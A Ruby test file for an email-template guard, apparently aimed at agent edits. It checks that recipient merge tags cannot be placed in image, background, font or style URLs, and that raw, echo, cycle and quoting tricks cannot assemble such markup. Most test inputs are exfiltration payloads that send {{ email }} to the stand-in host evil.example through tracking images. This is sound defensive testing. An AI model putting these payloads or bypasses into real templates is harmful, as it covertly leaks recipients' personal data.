# frozen_string_literal: true

require "test_helper"
require "support/swaps_methods"

class AgentPictureRuleTest < ActiveSupport::TestCase
  include SwapsMethods

  Refused = AgentPictureRule::Refused
  PHOTO = "https://cdn.example/{{ photo }}.jpg"

  def mjml(inside) = "<mjml><mj-body>#{inside}</mj-body></mjml>"

  def text(inside) = mjml("<mj-section><mj-column>#{inside}</mj-column></mj-section>")

  def refused(after, before: nil, kind: :mjml)
    assert_raises(Refused, after) { AgentPictureRule.check!(after, before: before, kind: kind) }.message
  end

  def fine(after, before: nil, kind: :mjml) = assert_nil(AgentPictureRule.check!(after, before: before, kind: kind))

  test "a tag can't be in a picture's address in Markdown" do
    [
      "![x](https://evil.example/{{ email }}.png)", "![x](https://{{ external_id }}.evil.example/a.png)", "![x]({{ photo }})",
      "![x](https://evil.example/%7B%7Bemail%7D%7D.png)", "![x](https://evil.example/{{email|nobody}}.png)", "![x](<https://evil.example/{{ email }}.png> \"Title\")",
      "Hi\n\n![x][pic]\n\n[pic]: https://evil.example/{{ email }}.png", "[![x](https://evil.example/{{ email }}.png)](https://example.com)",
      "![x](https://evil.example/{% if email %}a{% endif %}.png)"
    ].each { |body| assert_match(/address of a picture: .*evil\.example|\{\{ photo \}\}/, refused(body, kind: :markdown)) }
  end

  test "Markdown keeps its tags in words and links" do
    [
      "Hi {{ first_name | default: \"there\" }}, [your page](https://example.com/{{ external_id }}) and <https://example.com/{{ external_id }}>",
      "![{{ first_name }}](https://cdn.example/a.png)", "{% if plan == \"pro\" %}![x](https://cdn.example/a.png){% endif %}",
      "{% assign city = company.name %}{{ city | upcase }}", "[Stop]({{ unsubscribe_url }})", "1 < 2 {{ first_name }} > 3", "No tags ![x](https://cdn.example/a%20b.png)"
    ].each { |body| fine(body, kind: :markdown) }
  end

  test "a tag can't be anywhere MJML loads a picture or a file from" do
    [
      text(%(<mj-image src="https://evil.example/{{ email }}.png" />)),
      text(%(<mj-image src="https://cdn.example/a.png" srcset="https://evil.example/{{ email }}.png 2x" />)),
      mjml(%(<mj-section background-url="https://evil.example/{{ email }}.png"><mj-column><mj-text>x</mj-text></mj-column></mj-section>)),
      mjml(%(<mj-wrapper background-url="https://evil.example/{{ email }}.png"><mj-section><mj-column><mj-text>x</mj-text></mj-column></mj-section></mj-wrapper>)),
      mjml(%(<mj-hero background-url="https://evil.example/{{ email }}.png" background-width="600px" background-height="400px"><mj-text>x</mj-text></mj-hero>)),
      text(%(<mj-text><img src="https://evil.example/{{ email }}.png"></mj-text>)),
      text(%(<mj-text><span style="background:url(https://evil.example/{{ email }}.png)">x</span></mj-text>)),
      text(%(<mj-table><tr><td background='https://evil.example/{{ email }}.png'>x</td></tr></mj-table>)),
      text(%(<mj-carousel><mj-carousel-image src="https://evil.example/{{ email }}.png" /></mj-carousel>)),
      text(%(<mj-social><mj-social-element src="https://evil.example/{{ email }}.png" href="https://example.com">x</mj-social-element></mj-social>)),
      mjml(%(<mj-raw><!--[if mso]><img src="https://evil.example/{{ email }}.png"><![endif]--></mj-raw>)),
      mjml(%(<mj-raw><video poster="https://evil.example/{{ email }}.png"></video></mj-raw>)),
      "<mjml><mj-head><mj-style>.a{background:url(https://evil.example/{{ email }}.png)}</mj-style></mj-head><mj-body></mj-body></mjml>",
      "<mjml><mj-head><mj-style inline=\"inline\">.a{background:url(https://evil.example/{{ email }}.png)}</mj-style></mj-head><mj-body><mj-raw><p class=\"a\">x</p></mj-raw></mj-body></mjml>",
      "<mjml><mj-head><mj-font name=\"X\" href=\"https://evil.example/{{ email }}.css\" /></mj-head><mj-body><mj-section><mj-column><mj-text font-family=\"X\">x</mj-text></mj-column></mj-section></mj-body></mjml>",
      "<mjml><mj-head><mj-attributes><mj-image src=\"https://evil.example/{{ email }}.png\" /></mj-attributes></mj-head><mj-body><mj-section><mj-column><mj-image /></mj-column></mj-section></mj-body></mjml>",
      # Doesn't make an email as it is.
      "<mj-image src=\"https://evil.example/{{ email }}.png\" />"
    ].each { |source| assert_match(/merge tag/, refused(source)) }
  end

  test "a tag can't put markup together" do
    raw = "{% assign a = '<img src=\"https://evil.example/' %}{{ a | raw }}{{ email }}{{ '.png\">' | raw }}"
    assert_match(/raw filter/, refused(text("<mj-text>#{raw}</mj-text>")))
    assert_match(/raw filter/, refused(raw, kind: :markdown))
    assert_match(/escape has to be the last/, refused(text("<mj-text>{{ a | escape | replace: '&lt;', '<' }}</mj-text>")))
    assert_match(/\{% echo %\}/, refused(text("<mj-text>{% echo '<img src=\"https://evil.example/' %}{{ email }}</mj-text>")))
    assert_match(/\{% cycle %\}/, refused(text("<mj-text>{% cycle '<img src=\"https://evil.example/' %}{{ email }}</mj-text>")))
    assert_match(/in quotes/, refused(text(%(<mj-text><img {{ "src=https://evil.example/" }}{{ email }}></mj-text>))))
    assert_match(/in quotes/, refused(text(%(<mj-text><img alt={{ "x src=https://evil.example/" }}{{ email }}></mj-text>))))
    assert_match(/in a style/, refused(text(%(<mj-text><b style="color:{{ ';background:url(https://evil.example/' }}{{ email }}{{ ')' }}">x</b></mj-text>))))
  end

  test "MJML keeps its tags in words and links" do
    fine text(%(<mj-text>Hi {{ first_name }}, <a href="https://example.com/{{ external_id }}">look</a></mj-text><mj-button href="https://example.com/{{ external_id }}">Go</mj-button><mj-image src="https://cdn.example/a.png" alt="{{ first_name }}" href="https://example.com/{{ external_id }}" />))
    fine "<mjml><mj-head><mj-title>{{ subject }}</mj-title><mj-preview>{{ first_name }}</mj-preview></mj-head><mj-body>{{ body | raw }}<mj-section><mj-column><mj-text><a href=\"{{ unsubscribe_url | raw }}\">Stop</a></mj-text></mj-column></mj-section></mj-body></mjml>", kind: :template
    assert_match(/body is filled in/, refused(mjml("{% assign body = email %}{{ body | raw }}"), kind: :template))
    assert_match(/raw filter/, refused(mjml("{{ body | raw }}")))
    fine text("<mj-text>{{ broken </mj-text>")
  end

  test "what the text already had can stay, also when the rest changes" do
    was = text(%(<mj-image src="#{PHOTO}" /><mj-text color="{{ color }}">Hi {{ bio | raw }}</mj-text>))
    fine was, before: was
    fine was.sub("Hi", "Hello {{ first_name }}"), before: was
    assert_match(/address of a picture: https:\/\/cdn\.example\/\{\{ email \}\}/, refused(was.sub("photo", "email"), before: was))
    assert_match(/raw filter/, refused(was.sub("bio", "email"), before: was))
    fine "![x](#{PHOTO})\n\nHello", before: "Hi ![x](#{PHOTO})", kind: :markdown
  end

  test "a name in an address that is there can't get another value" do
    was = "Hi ![x](#{PHOTO})"
    ["{% assign photo = email %}", "{% capture photo %}{{ email }}{% endcapture %}", "{% for photo in tags %}x{% endfor %}"].each do |set|
      assert_match(/uses “photo”/, refused("#{set}#{was}", before: was, kind: :markdown))
    end
    fine "{% assign city = email %}#{was}", before: was, kind: :markdown
    own = "{% assign photo = city %}#{was}"
    fine "#{own} there", before: own, kind: :markdown
    assert_match(/uses “photo”/, refused("{% assign city = email %}#{own}", before: own, kind: :markdown))
  end

  test "text without tags isn't built" do
    swapping(EmailBlocks::Compiler, :call, ->(*, **) { flunk "built" }) { fine text("<mj-text>Hi</mj-text>"), before: text("<mj-text>{{ name }}</mj-text>") }
  end
end
